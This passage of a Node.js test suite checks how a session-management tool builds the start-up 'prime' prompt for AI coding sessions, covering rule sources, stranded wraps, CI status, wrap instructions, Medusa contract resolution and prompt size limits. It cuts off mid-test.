'use strict';

const { describe, it, before, after, beforeEach, afterEach, mock } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const os = require('node:os');
const { setLevel } = require('../lib/logger');

setLevel('error');

const store = require('../lib/store');
const medusa = require('../lib/medusa');
const { censusFeatureIndex, formatStubClock } = require('../lib/feature-index-prime');

/** The closing sentence of the prime's wrap directive: present whenever the directive is. */
const WRAP_DIRECTIVE_TAIL = 'Nothing you print opens the wrap drawer.';
const { installTmuxGuard, removeTmuxGuard, reapFixtureSessions } = require('./_tmux-guard');
const { liftBody } = require('./helpers/lift');

describe('sessions', () => {
  let tmpDir;
  let projectsDir;

  before(() => {
    // #902: `launchSession` calls tmux.createSession UNCONDITIONALLY, so a block
    // that stubs only `hasSession` still spawns a real engine process that
    // outlives the run. Make the real one unreachable; a block that needs it
    // stubs it and fails loudly if it forgets.
    installTmuxGuard();

    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'tc-sessions-'));
    store._setBasePath(tmpDir);
    store.init();

    // Create a projects directory
    projectsDir = path.join(tmpDir, 'projects');
    fs.mkdirSync(projectsDir, { recursive: true });

    // Set the projectsDir in config
    const config = store.config.load();
    config.projectsDir = projectsDir;
    store.config.save(config);
  });

  after(() => {
    store.close();
    // Reap before the temp root goes: a session whose cwd has been deleted is
    // the exact broken state #902 reported, so order matters here.
    removeTmuxGuard();
    const leaked = reapFixtureSessions(['orphan-test', 'stale-wrap', 'prime-test']);
    fs.rmSync(tmpDir, { recursive: true, force: true });
    assert.deepEqual(leaked, [], `test suite leaked tmux sessions: ${leaked.join(', ')}`);
  });

  // Since sessions.js depends on tmux (shell commands), we test the logic
  // that doesn't require actual tmux sessions

  describe('generatePrimePrompt', () => {
    let sessions;
    let projectId;

    before(() => {
      sessions = require('../lib/sessions');

      // Create a project in the store
      const projDir = path.join(projectsDir, 'prime-test');
      fs.mkdirSync(projDir, { recursive: true });

      const project = store.projects.create({
        name: 'prime-test',
        path: projDir,
        engine: 'claude'
      });
      projectId = project.id;
    });

    it('generates a prime prompt with project name', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');
      const prompt = sessions.generatePrimePrompt(project, engine);

      assert.ok(prompt.includes('prime-test'));
      assert.ok(prompt.includes('Session Start'));
    });

    it('carries the launch heal report when there is one, and nothing when there is not (#1511)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');
      const line = 'TangleClaw housekeeping: moved lastWrapSha out of project.json into the untracked .tangleclaw/state.json. Nothing was committed.';
      assert.ok(sessions.generatePrimePrompt(project, engine, { healReport: line }).includes(line));
      assert.doesNotMatch(sessions.generatePrimePrompt(project, engine, { healReport: null }), /TangleClaw housekeeping/);
    });

    it('says whether the project has stranded wraps, on every engine (#868)', () => {
      const project = store.projects.getByName('prime-test');
      const before = sessions.generatePrimePrompt(project, store.engines.get('claude'));
      assert.match(before, /Stranded wraps: none recorded for this project\./);

      const stranded = require('../lib/stranded-wraps');
      stranded.record({
        projectId: project.id, remote: 'https://github.com/example/prime.git',
        branch: 'wrap/20260916-prime-test', headSha: 'd'.repeat(40)
      });
      try {
        for (const engineId of ['claude', 'codex', 'gemini']) {
          const engine = store.engines.get(engineId);
          if (!engine) continue;
          const prompt = sessions.generatePrimePrompt(project, engine);
          assert.match(prompt, /## Stranded wraps/, engineId);
          assert.ok(prompt.includes(`\`wrap/20260916-prime-test\` at \`${'d'.repeat(40)}\``), engineId);
        }
        assert.ok(store.engines.get('codex') || store.engines.get('gemini'),
          'the engine-parity loop must cover at least one engine besides claude');
      } finally {
        // An unacknowledged stranded wrap holds every later launch and wrap of
        // this shared fixture project, so this case settles the one it made.
        stranded.acknowledge(project, { branch: 'wrap/20260916-prime-test', headSha: 'd'.repeat(40) }, null);
      }
    });

    it('includes the latest GitHub check of stranded wraps, on every engine (#1543)', () => {
      const project = store.projects.getByName('prime-test');
      store.activity.log({
        projectId: project.id, eventType: 'wrap.strand_check',
        detail: { remote: null, outcome: 'failed', ok: false, reason: 'gh is not installed', at: '2026-09-16T11:00:00.000Z' }
      });
      for (const engineId of ['claude', 'codex', 'gemini']) {
        const engine = store.engines.get(engineId);
        if (!engine) continue;
        const prompt = sessions.generatePrimePrompt(project, engine);
        assert.match(prompt, /GitHub check: couldn't check at 2026-09-16 11:00 UTC \(gh is not installed\)/, engineId);
      }
    });

    it('names every rule source in force, in the engine\'s own config filename — never a hard-coded CLAUDE.md (#796)', () => {
      const project = store.projects.getByName('prime-test');
      const claude = store.engines.get('claude');

      const onClaude = sessions.generatePrimePrompt(project, claude);
      assert.match(onClaude, /## Rule sources in force/);
      assert.match(onClaude, /2 binding rule sources reach this session/, 'global + project rules; this fixture is ungoverned');
      assert.match(onClaude, /1\. TangleClaw global rules — `data\/global-rules.md`, carried in the managed block of `CLAUDE\.md`\./);
      assert.match(onClaude, /2\. TangleClaw project rules — none were active when this session launched; a \*\*Project Rules\*\* block in your context, if present, is in force\./);
      assert.match(onClaude, /when two disagree, say so rather than pick one silently/);
      assert.doesNotMatch(onClaude, /methodology/i, 'an ungoverned project has no third source');

      // No filename declared: the fallback names "the engine's config file",
      // never a guessed one.
      const nameless = { ...claude, configFormat: undefined };
      assert.match(sessions.generatePrimePrompt(project, nameless), /carried in the managed block of the engine's config file\./);
    });

    it('names the project rules\' channel and states no count, which a clear would make stale (#796, #2317)', () => {
      const dir = path.join(projectsDir, 'prime-counted');
      fs.mkdirSync(dir, { recursive: true });
      store.projects.create({ name: 'prime-counted', path: dir, engine: 'claude' });
      const project = store.projects.getByName('prime-counted');
      const claude = store.engines.get('claude');
      store.sessionRules.create({ content: 'one', projectId: project.id });

      store.projectConfig.save(dir, { engine: 'claude', silentPrime: false });
      assert.match(sessions.generatePrimePrompt(project, claude),
        /2\. TangleClaw project rules — startup rules for this project, as the rules block lists them, delivered in this prime\./);

      store.sessionRules.create({ content: 'two', projectId: project.id });
      store.projectConfig.save(dir, { engine: 'claude', silentPrime: true });
      assert.match(sessions.generatePrimePrompt(project, claude),
        /2\. TangleClaw project rules — startup rules for this project, as the rules block lists them, delivered through the rules hook\./);
    });

    it('on a plugin-governed Claude project the plugin is a source and the global rules are said NOT to reach it by file (#796)', () => {
      const dir = path.join(projectsDir, 'prime-governed');
      fs.mkdirSync(path.join(dir, '.claude'), { recursive: true });
      fs.writeFileSync(path.join(dir, '.claude', 'settings.json'),
        JSON.stringify({ enabledPlugins: { 'prawduct@prawduct': true } }));
      store.projects.create({ name: 'prime-governed', path: dir, engine: 'claude' });
      const project = store.projects.getByName('prime-governed');

      const prompt = sessions.generatePrimePrompt(project, store.engines.get('claude'));
      // The #1021 operational block carries no rules tiers, so claiming the
      // managed block delivers the global rules here would be a false
      // delivery claim — the exact shape this train removes.
      assert.match(prompt, /2 binding rule sources reach this session/, 'project rules + the plugin; the global rules are not delivered here');
      assert.doesNotMatch(prompt, /carried in the managed block/);
      assert.match(prompt, /global rules \(`data\/global-rules.md`\) do NOT reach this project by file/);
      assert.match(prompt, /2\. Plugin methodology \(prawduct\)[^\n]*owns merge strategy and commit attribution trailers\./,
        'the topics the plugin owns are the guard\'s list, verbatim');

      // The engine gate is measured on THIS governed fixture: on a non-Claude
      // engine the plugin channel cannot apply, so it is not listed.
      const onCodex = sessions.generatePrimePrompt(project, store.engines.get('codex'));
      assert.match(onCodex, /managed block of `\.codex\.yaml`/, 'the filename is the profile\'s, not Claude\'s');
      assert.doesNotMatch(onCodex, /CLAUDE\.md/, 'a non-Claude prime must not name Claude\'s file');
      assert.doesNotMatch(onCodex, /Plugin methodology/, 'plugin governance cannot apply on a non-Claude engine');
    });

    it('tells a governed launch about legacy sections its managed block duplicates, and removes nothing (#1911)', () => {
      const dir = path.join(projectsDir, 'prime-governed-legacy');
      fs.mkdirSync(path.join(dir, '.claude'), { recursive: true });
      fs.writeFileSync(path.join(dir, '.claude', 'settings.json'),
        JSON.stringify({ enabledPlugins: { 'prawduct@prawduct': true } }));
      const carrier = path.join(dir, 'CLAUDE.md');
      const text = '# CLAUDE.md — Generated by TangleClaw\n\n## Core Rules (Enforced)\n\n- A rule\n\n'
        + '## Session Memory\n\nGuide.\n\n<!-- PRAWDUCT:ANCHOR -->\n## Governance (Prawduct)\n\n'
        + '<!-- BEGIN:tangleclaw -->\n## Session Memory\n\nGuide.\n<!-- END:tangleclaw -->\n';
      fs.writeFileSync(carrier, text);
      store.projects.create({ name: 'prime-governed-legacy', path: dir, engine: 'claude' });
      const project = store.projects.getByName('prime-governed-legacy');

      const prompt = sessions.generatePrimePrompt(project, store.engines.get('claude'));
      assert.match(prompt, /`CLAUDE\.md` still holds 1 legacy TangleClaw item \(sections or bootstrap bullets\) above the Prawduct anchor/);
      assert.ok(prompt.includes(require('../lib/legacy-claude-md').repairCommand(dir)),
        'the note names the absolute, runnable command — the governed project has no scripts/ of its own');
      assert.equal(fs.readFileSync(carrier, 'utf8'), text, 'the prime reports; it never repairs');

      // A governed project whose legacy region holds no duplicate gets no such note.
      const cleanDir = path.join(projectsDir, 'prime-governed-clean');
      fs.mkdirSync(path.join(cleanDir, '.claude'), { recursive: true });
      fs.writeFileSync(path.join(cleanDir, '.claude', 'settings.json'),
        JSON.stringify({ enabledPlugins: { 'prawduct@prawduct': true } }));
      fs.writeFileSync(path.join(cleanDir, 'CLAUDE.md'), text.replace('## Session Memory\n\nGuide.\n\n<!-- PRAWDUCT', '<!-- PRAWDUCT'));
      store.projects.create({ name: 'prime-governed-clean', path: cleanDir, engine: 'claude' });
      const clean = sessions.generatePrimePrompt(store.projects.getByName('prime-governed-clean'), store.engines.get('claude'));
      assert.doesNotMatch(clean, /legacy TangleClaw (item|content)/);

      // An unboundable legacy region is reported too, and still left alone.
      const refusedText = text.replace('## Core Rules (Enforced)', '## Session Memory\n\nstray\n\n## Core Rules (Enforced)');
      fs.writeFileSync(carrier, refusedText);
      const refused = sessions.generatePrimePrompt(project, store.engines.get('claude'));
      assert.match(refused, /cannot be bounded safely/);
      assert.equal(fs.readFileSync(carrier, 'utf8'), refusedText);
    });

    it('names a vendored methodology hook as the third source (#796)', () => {
      const dir = path.join(projectsDir, 'prime-vendored');
      fs.mkdirSync(path.join(dir, 'tools', 'product-hook'), { recursive: true });
      store.projects.create({ name: 'prime-vendored', path: dir, engine: 'claude' });
      const project = store.projects.getByName('prime-vendored');

      const prompt = sessions.generatePrimePrompt(project, store.engines.get('claude'));
      assert.match(prompt, /3 binding rule sources reach this session/);
      assert.match(prompt, /3\. Vendored methodology hook \(`tools\/product-hook`\)/);
      assert.match(prompt, /1\. TangleClaw global rules — `data\/global-rules.md`, carried in the managed block/, 'a vendored project still gets the full managed block');
    });

    it('tells the session its base branch is red, and says unknown when it could not look (#991)', () => {
      const ciStatus = require('../lib/ci-status');
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');
      const real = ciStatus.readCached;
      try {
        ciStatus.readCached = () => ({
          state: 'failing', branch: 'main', runUrl: 'https://github.com/o/r/actions/runs/9',
          sha: '0123456789abcdef', workflow: 'Tests', updatedAt: '2026-08-18T07:00:00Z', reason: 'failure'
        });
        const red = sessions.generatePrimePrompt(project, engine);
        assert.match(red, /main is FAILING/, 'a red base branch is the first thing a session should know');
        assert.match(red, /actions\/runs\/9 on 0123456/);
        // Ahead of the rules and resume blocks: a base branch that is broken
        // governs every PR the session opens.
        assert.ok(red.indexOf('is FAILING') < red.indexOf('## Wrapping this session'));

        ciStatus.readCached = () => ({ state: 'unknown', branch: 'main', reason: 'gh is not installed' });
        const unknown = sessions.generatePrimePrompt(project, engine);
        assert.match(unknown, /Base branch CI: \*\*unknown\*\* — gh is not installed/);

        ciStatus.readCached = () => ({ state: 'passing', branch: 'main' });
        const green = sessions.generatePrimePrompt(project, engine);
        assert.doesNotMatch(green, /Base branch CI/, 'green renders nothing — noise trains the reader to skip the red one');
      } finally {
        ciStatus.readCached = real;
      }
    });

    it('tells the AI how a session ends, and never names the retired pane-text wrap marker (#2027)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');
      const prompt = sessions.generatePrimePrompt(project, engine);

      assert.ok(prompt.includes('## Wrapping this session'), 'prime should say how a session ends');
      assert.ok(prompt.includes('Wrap button'), 'the full wrap starts from the explicit Wrap button');
      assert.ok(prompt.includes('tc finalize --reason'), 'the governed headless path is named');
      assert.ok(prompt.includes(WRAP_DIRECTIVE_TAIL), 'the prime says printed text opens nothing');
      assert.equal(prompt.includes(['TANGLECLAW', 'WRAP'].join('_')), false,
        'no instruction to print a marker: pane text is not a request channel');
    });

    it('injects the session-ownership identity block (#347 Slice 3)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');
      const prompt = sessions.generatePrimePrompt(project, engine);

      assert.ok(prompt.includes('## Session Ownership'), 'prime should carry the ownership identity block');
      assert.ok(prompt.includes('Owned project: `prime-test`'), 'prime should name the owned project');
    });

    it('injects the ecosystem birth-awareness primer with the resolved numeric id (#1122)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');
      const prompt = sessions.generatePrimePrompt(project, engine);

      assert.ok(prompt.includes('## TangleClaw Ecosystem'),
        'every prime must carry the ecosystem primer — birth knowledge, not a cross-session tutorial');
      assert.ok(prompt.includes(`numeric project id is ${projectId}`),
        'the primer must hand the session ITS id, resolved — the #1121 name-vs-id trap');
    });

    describe('Medusa switchboard section (MED-2K9P v2 T1)', () => {
      let projDir;
      let savedEnv;

      before(() => {
        projDir = path.join(projectsDir, 'prime-test');
        savedEnv = process.env.MEDUSA_CONTRACT_PATH;
      });

      afterEach(() => {
        if (savedEnv === undefined) delete process.env.MEDUSA_CONTRACT_PATH;
        else process.env.MEDUSA_CONTRACT_PATH = savedEnv;
        store.projectConfig.save(projDir, {});
        // #557 fixtures — continuity index + oversized contract must never
        // leak into sibling tests (readIndex flips the prime into its Resume
        // branch for every later generatePrimePrompt call).
        fs.rmSync(path.join(projDir, '.tangleclaw'), { recursive: true, force: true });
        fs.rmSync(path.join(projDir, 'fixture-contract.md'), { force: true });
      });

      it('injects contract + identity + role for an opted-in launch', () => {
        const contractFile = path.join(projDir, 'fixture-contract.md');
        fs.writeFileSync(contractFile, '# Fixture Consumer Contract\nRegister then drain.\n');
        process.env.MEDUSA_CONTRACT_PATH = contractFile;
        store.projectConfig.save(projDir, { medusaEnabled: true });

        const project = store.projects.getByName('prime-test');
        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(project, engine, { medusaWorkspaceId: 'prime-test-cafe0123' });

        assert.ok(prompt.includes('## Medusa Switchboard'), 'prime should carry the switchboard section');
        assert.ok(prompt.includes('`prime-test-cafe0123`'), 'prime should carry the exact workspace id');
        assert.ok(prompt.includes('the initiator ends the conversation'), 'prime should carry the participant role');
        assert.ok(prompt.includes('GET /api/sessions/prime-test/medusa/messages'), 'prime should point at the TC inbox API');
        assert.ok(prompt.includes('do NOT register your own WS connection'), 'prime must forbid a second consumer on the id');
        assert.ok(prompt.includes('x-tangleclaw-engine-thread'),
          'prime must warn a rotated coordinator off a raw call the epoch gate refuses (#2034 item 1)');
        assert.ok(prompt.includes('# Fixture Consumer Contract'), 'prime should embed the contract text');
        assert.ok(prompt.includes(contractFile), 'prime should name the contract source');
      });

      // These two anchor on the section HEADING LINE and the workspace id, not
      // the phrase "Medusa Switchboard": since #1122 the ecosystem primer
      // deliberately NAMES the section (in backticks) in every prime, so a
      // session can tell opted-in from not by the section's presence. The
      // property pinned here is unchanged — the dedicated section itself, and
      // any identity, must not inject.
      it('injects no switchboard SECTION when medusaEnabled is off, even if an id is passed', () => {
        const project = store.projects.getByName('prime-test');
        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(project, engine, { medusaWorkspaceId: 'prime-test-cafe0123' });
        assert.equal(prompt.split('\n').some((l) => l.trim() === '## Medusa Switchboard'), false);
        assert.equal(prompt.includes('prime-test-cafe0123'), false,
          'no identity may leak into a non-opted-in prime');
      });

      it('injects no switchboard SECTION without a workspace id (non-launch callers never fabricate identity)', () => {
        store.projectConfig.save(projDir, { medusaEnabled: true });
        const project = store.projects.getByName('prime-test');
        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(project, engine);
        assert.equal(prompt.split('\n').some((l) => l.trim() === '## Medusa Switchboard'), false);
      });

      it('still injects identity + role with an HONEST note when the contract is unresolvable', () => {
        process.env.MEDUSA_CONTRACT_PATH = path.join(projDir, 'no-such-contract.md');
        store.projectConfig.save(projDir, { medusaEnabled: true });

        const project = store.projects.getByName('prime-test');
        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(project, engine, { medusaWorkspaceId: 'prime-test-cafe0123' });

        assert.ok(prompt.includes('`prime-test-cafe0123`'), 'identity still injects');
        assert.ok(prompt.includes('consumer contract — UNAVAILABLE'), 'missing contract is surfaced, not silent');
        assert.ok(prompt.includes('no-such-contract.md'), 'the tried path is named');
      });

      // #873 — a third-party install registered an ordinary project named
      // "Medusa". The resolver matched on the name alone, so every opted-in
      // session probed that project and reported it as a broken Medusa
      // checkout. The name-match path had NO coverage at all — every test above
      // reaches the contract through the MEDUSA_CONTRACT_PATH seam — which is
      // exactly why the defect shipped. These three exercise it directly.
      describe('#873: a project named "Medusa" is a candidate, not an identity', () => {
        let medusaProjDir;

        beforeEach(() => {
          // Registered under the switchboard's name, but an unrelated project.
          medusaProjDir = path.join(projectsDir, 'Medusa');
          fs.mkdirSync(medusaProjDir, { recursive: true });
          store.projects.create({ name: 'Medusa', path: medusaProjDir, engine: 'claude' });
          delete process.env.MEDUSA_CONTRACT_PATH;
          store.projectConfig.save(projDir, { medusaEnabled: true });
        });

        afterEach(() => {
          const registered = store.projects.getByNameCaseInsensitive('medusa');
          if (registered) store.projects.delete(registered.id);
          fs.rmSync(medusaProjDir, { recursive: true, force: true });
        });

        it('does not select an unrelated project that merely shares the name', () => {
          const project = store.projects.getByName('prime-test');
          const engine = store.engines.get('claude');
          const prompt = sessions.generatePrimePrompt(project, engine, { medusaWorkspaceId: 'prime-test-cafe0123' });

          assert.ok(prompt.includes('consumer contract — UNAVAILABLE'), 'absence is still surfaced');
          assert.equal(
            prompt.includes(medusaProjDir), false,
            'the unrelated project must not be named — doing so asserts an identity never established'
          );
          assert.ok(
            prompt.includes('no local Medusa checkout identified'),
            'the message must report no checkout, not a broken one'
          );
          assert.ok(
            prompt.includes('MEDUSA_CONTRACT_PATH'),
            'the operator needs the override named to have any way to act on this'
          );
        });

        it('selects it once it carries the contract, and injects that contract', () => {
          fs.mkdirSync(path.join(medusaProjDir, 'docs'), { recursive: true });
          fs.writeFileSync(
            path.join(medusaProjDir, medusa.CONTRACT_RELATIVE_PATH),
            '# Corroborated Consumer Contract\nRegister then drain.\n'
          );

          const project = store.projects.getByName('prime-test');
          const engine = store.engines.get('claude');
          const prompt = sessions.generatePrimePrompt(project, engine, { medusaWorkspaceId: 'prime-test-cafe0123' });

          assert.ok(
            prompt.includes('# Corroborated Consumer Contract'),
            'a corroborated checkout still resolves — the fix must not disable name-based discovery'
          );
          assert.ok(prompt.includes(medusaProjDir), 'the resolved source is named');
        });

        it('treats an EMPTY contract as no corroboration, not as a checkout', () => {
          // `readContract` accepts only a non-blank doc, so corroborating on
          // mere existence would admit a candidate the read then rejects — the
          // #873 shape again, the prime naming a project we just declined to
          // trust.
          fs.mkdirSync(path.join(medusaProjDir, 'docs'), { recursive: true });
          fs.writeFileSync(path.join(medusaProjDir, medusa.CONTRACT_RELATIVE_PATH), '   \n\n');

          const project = store.projects.getByName('prime-test');
          const engine = store.engines.get('claude');
          const prompt = sessions.generatePrimePrompt(project, engine, { medusaWorkspaceId: 'prime-test-cafe0123' });

          assert.ok(prompt.includes('consumer contract — UNAVAILABLE'), 'absence is still surfaced');
          assert.equal(
            prompt.includes(medusaProjDir), false,
            'a blank contract must not promote an unrelated project into being named'
          );
          assert.ok(prompt.includes('no local Medusa checkout identified'), 'reports no checkout, not a broken one');
        });

        it('lets the env override win over a corroborated checkout', () => {
          fs.mkdirSync(path.join(medusaProjDir, 'docs'), { recursive: true });
          fs.writeFileSync(
            path.join(medusaProjDir, medusa.CONTRACT_RELATIVE_PATH),
            '# Checkout Contract\n'
          );
          const envDoc = path.join(projDir, 'fixture-contract.md');
          fs.writeFileSync(envDoc, '# Override Contract\n');
          process.env.MEDUSA_CONTRACT_PATH = envDoc;

          const project = store.projects.getByName('prime-test');
          const engine = store.engines.get('claude');
          const prompt = sessions.generatePrimePrompt(project, engine, { medusaWorkspaceId: 'prime-test-cafe0123' });

          assert.ok(prompt.includes('# Override Contract'), 'the explicit override still takes priority');
          assert.equal(prompt.includes('# Checkout Contract'), false, 'the checkout must not shadow the override');
        });
      });

      // #3053 — a Medusa checkout is often a Medusa PM session's workspace and
      // registered as "Medusa-PM", so every launch on such a host printed the
      // contract as UNAVAILABLE. "Medusa-PM" is now a second candidate name,
      // vetted exactly as "Medusa" is: the name finds it, the contract
      // corroborates it.
      describe('#3053: a project named "Medusa-PM" is the second candidate', () => {
        const created = [];

        /**
         * Register a project under `name`, optionally holding a contract doc.
         * @param {string} name - Project name to register
         * @param {string|null} contract - Contract text, or null for none
         * @param {string} [dirName] - Directory name, when it must differ from `name`
         * @returns {string} The project's directory
         */
        function registerCheckout(name, contract, dirName = name) {
          const dir = path.join(projectsDir, dirName);
          fs.mkdirSync(dir, { recursive: true });
          if (contract !== null) {
            fs.mkdirSync(path.join(dir, 'docs'), { recursive: true });
            fs.writeFileSync(path.join(dir, medusa.CONTRACT_RELATIVE_PATH), contract);
          }
          created.push(store.projects.create({ name, path: dir, engine: 'claude' }));
          return dir;
        }

        /** @returns {string} The prime prompt for the opted-in fixture project. */
        function prime() {
          const project = store.projects.getByName('prime-test');
          const engine = store.engines.get('claude');
          return sessions.generatePrimePrompt(project, engine, { medusaWorkspaceId: 'prime-test-cafe0123' });
        }

        beforeEach(() => {
          delete process.env.MEDUSA_CONTRACT_PATH;
          store.projectConfig.save(projDir, { medusaEnabled: true });
        });

        afterEach(() => {
          while (created.length) {
            const p = created.pop();
            store.projects.delete(p.id);
            fs.rmSync(p.path, { recursive: true, force: true });
          }
        });

        it('resolves the contract from a "Medusa-PM" checkout when no "Medusa" is registered', () => {
          const dir = registerCheckout('Medusa-PM', '# PM Checkout Contract\nRegister then drain.\n');
          const prompt = prime();
          assert.ok(prompt.includes('# PM Checkout Contract'), 'the contract is injected');
          assert.equal(prompt.includes('consumer contract — UNAVAILABLE'), false);
          assert.ok(prompt.includes(dir), 'the resolved source is named');
        });

        it('matches the name case-insensitively, like "Medusa"', () => {
          registerCheckout('MEDUSA-pm', '# Mixed Case Contract\n');
          assert.ok(prime().includes('# Mixed Case Contract'));
        });

        it('falls back to "Medusa-PM" when a "Medusa" is registered but carries no contract', () => {
          // Its own directory name: '.../Medusa' would be a string prefix of
          // '.../Medusa-PM' and make the not-named assertion vacuous.
          const unrelated = registerCheckout('Medusa', null, 'unrelated-medusa');
          const pm = registerCheckout('Medusa-PM', '# PM Checkout Contract\n');
          const prompt = prime();
          assert.ok(prompt.includes('# PM Checkout Contract'), 'the corroborated second candidate wins');
          assert.ok(prompt.includes(pm));
          assert.equal(prompt.includes(unrelated), false, 'the uncorroborated "Medusa" is still never named');
        });

        it('prefers a corroborated "Medusa" over a corroborated "Medusa-PM"', () => {
          registerCheckout('Medusa', '# Medusa Contract\n');
          registerCheckout('Medusa-PM', '# PM Checkout Contract\n');
          const prompt = prime();
          assert.ok(prompt.includes('# Medusa Contract'));
          assert.equal(prompt.includes('# PM Checkout Contract'), false, '"Medusa" is tried first');
        });

        it('gives "Medusa-PM" no free pass: without a contract it is not a checkout, and is never named', () => {
          const dir = registerCheckout('Medusa-PM', '  \n');
          const prompt = prime();
          assert.ok(prompt.includes('consumer contract — UNAVAILABLE'), 'absence is still surfaced');
          assert.ok(prompt.includes('no local Medusa checkout identified'), 'reports no checkout, not a broken one');
          assert.equal(prompt.includes(dir), false, 'an uncorroborated candidate must not be named');
        });

        it('matches the exact name only: a project merely starting with "Medusa-PM" is not a candidate', () => {
          const dir = registerCheckout('Medusa-PM-old', '# Stale Contract\n');
          const prompt = prime();
          assert.equal(prompt.includes('# Stale Contract'), false);
          assert.equal(prompt.includes(dir), false);
          assert.ok(prompt.includes('consumer contract — UNAVAILABLE'));
        });

        it('lets the env override win over a corroborated "Medusa-PM"', () => {
          registerCheckout('Medusa-PM', '# PM Checkout Contract\n');
          const envDoc = path.join(projDir, 'fixture-contract.md');
          fs.writeFileSync(envDoc, '# Override Contract\n');
          process.env.MEDUSA_CONTRACT_PATH = envDoc;
          const prompt = prime();
          assert.ok(prompt.includes('# Override Contract'));
          assert.equal(prompt.includes('# PM Checkout Contract'), false);
        });
      });

      it('tells the session participation is event-driven, not a boot task (#557)', () => {
        const contractFile = path.join(projDir, 'fixture-contract.md');
        fs.writeFileSync(contractFile, '# Fixture Consumer Contract\nRegister then drain.\n');
        process.env.MEDUSA_CONTRACT_PATH = contractFile;
        store.projectConfig.save(projDir, { medusaEnabled: true });

        const project = store.projects.getByName('prime-test');
        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(project, engine, { medusaWorkspaceId: 'prime-test-cafe0123' });

        assert.ok(
          prompt.includes('This section is context, not a task'),
          'the switchboard section must not read as a boot mission'
        );
      });

      it('permits exactly one startup action: a message the project rules require, and nothing else (#1874)', () => {
        const contractFile = path.join(projDir, 'fixture-contract.md');
        fs.writeFileSync(contractFile, '# Fixture Consumer Contract\nRegister then drain.\n');
        process.env.MEDUSA_CONTRACT_PATH = contractFile;
        store.projectConfig.save(projDir, { medusaEnabled: true });

        const project = store.projects.getByName('prime-test');
        const engine = store.engines.get('claude');
        const E = sessions.MEDUSA_STARTUP_EXCEPTION;
        for (const [label, opts, form, other] of [
          ['with a sequence', { launchSequence: true }, E.sequence, E.noSequence],
          ['without one', {}, E.noSequence, E.sequence]
        ]) {
          const prompt = sessions.generatePrimePrompt(project, engine, { medusaWorkspaceId: 'prime-test-cafe0123', ...opts });
          const context = prompt.indexOf('This section is context, not a task');
          const exception = prompt.indexOf(form);
          assert.ok(context > -1, `${label}: the general prohibition still stands`);
          assert.ok(exception > context, `${label}: the exception follows the prohibition it narrows`);
          assert.equal(prompt.slice(context, exception).includes('\n'), false, `${label}: in the same bullet`);
          assert.equal(prompt.includes(other), false, `${label}: only the matching form`);
        }
        // A launch without a sequence has nothing to attest: `tc start ready`
        // answers 409 there, so its form must not send the agent to it.
        assert.doesNotMatch(E.noSequence, /tc start ready/);
        assert.match(E.sequence, /after `tc start ready`/);
        for (const form of [E.sequence, E.noSequence]) {
          assert.match(form, /project's rules require/);
          assert.match(form, /looking up only its named recipient; nothing else/);
        }
      });

      it('#557 regression: directive sections survive the prime cap — the contract yields, honestly', () => {
        // Its own project, not the shared prime-test: earlier cases leave state on
        // that one (an acknowledged stranded wrap, a GitHub check) whose lines take
        // room from the contract, so the trim this case asserts would depend on
        // which cases ran before it.
        const ownDir = path.join(projectsDir, 'prime-557');
        fs.mkdirSync(ownDir, { recursive: true });
        const project = store.projects.getByName('prime-557')
          || store.projects.create({ name: 'prime-557', path: ownDir, engine: 'claude' });
        try {
          // An oversized contract: alone it exceeds the prime's token cap
          // several times over. Pre-fix, the
          // blind tail truncation cut the Resume wait-guard and the wrap
          // instructions out of the prime — the #557 live regression.
          const contractFile = path.join(ownDir, 'fixture-contract.md');
          fs.writeFileSync(contractFile, '# Big Consumer Contract\n' + 'protocol detail line\n'.repeat(1500));
          process.env.MEDUSA_CONTRACT_PATH = contractFile;
          store.projectConfig.save(ownDir, { medusaEnabled: true });
          const continuityDir = path.join(ownDir, '.tangleclaw', 'continuity');
          fs.mkdirSync(continuityDir, { recursive: true });
          fs.writeFileSync(path.join(continuityDir, 'index.md'), [
            '# Continuity Index — prime-557',
            '',
            '## Current state',
            'Mid-build on the fixture feature.',
            '',
            '## Next action',
            '- finish the fixture feature',
            ''
          ].join('\n'));

          const engine = store.engines.get('claude');
          const prompt = sessions.generatePrimePrompt(project, engine, { medusaWorkspaceId: 'prime-test-cafe0123' });

          // Every load-bearing directive survives the cap.
          assert.ok(prompt.includes('## Resume'), 'Resume block survives the cap');
          assert.ok(prompt.includes('MUST NOT start the work'), 'the wait-for-confirmation guard survives the cap');
          assert.ok(prompt.includes('## Wrapping this session'), 'wrap instructions survive the cap');
          assert.ok(prompt.includes(WRAP_DIRECTIVE_TAIL), 'the wrap directive survives the cap');
          assert.ok(prompt.includes('`prime-test-cafe0123`'), 'the workspace identity survives the cap');
          // The contract yields — trimmed with an honest note, or (at a tighter
          // margin, same as `_medusaContractSection`'s own dedicated branch
          // tests) omitted with a pointer — but never a blind slice. Which of
          // the two honest branches fires here is incidental to what this case
          // is actually about (every OTHER directive section surviving the
          // cap); both are asserted explicitly and in isolation elsewhere.
          assert.ok(
            /truncated to fit the prime size budget|Omitted to fit the prime size budget/.test(prompt),
            'the contract yields honestly, trimmed or omitted, never a blind slice'
          );
          assert.ok(prompt.includes(contractFile), 'the trim or omission note names the source doc');
          assert.equal(
            prompt.includes('[Prime prompt truncated]'), false,
            'the blind tail truncation must not fire on the medusa path'
          );
          // Against the budget the ENGINE declares, not the fallback constant —
          // measuring against 16,000 while claude declares 10,000 leaves 6,000
          // characters unasserted on the path that actually ships.
          const declared = sessions._resolvePrimeBudget(engine, { viaStartupHook: true });
          assert.ok(prompt.length <= declared,
            `prime length ${prompt.length} must fit the declared budget ${declared}`);
        } finally {
          store.projectConfig.save(ownDir, {});
          fs.rmSync(path.join(ownDir, '.tangleclaw'), { recursive: true, force: true });
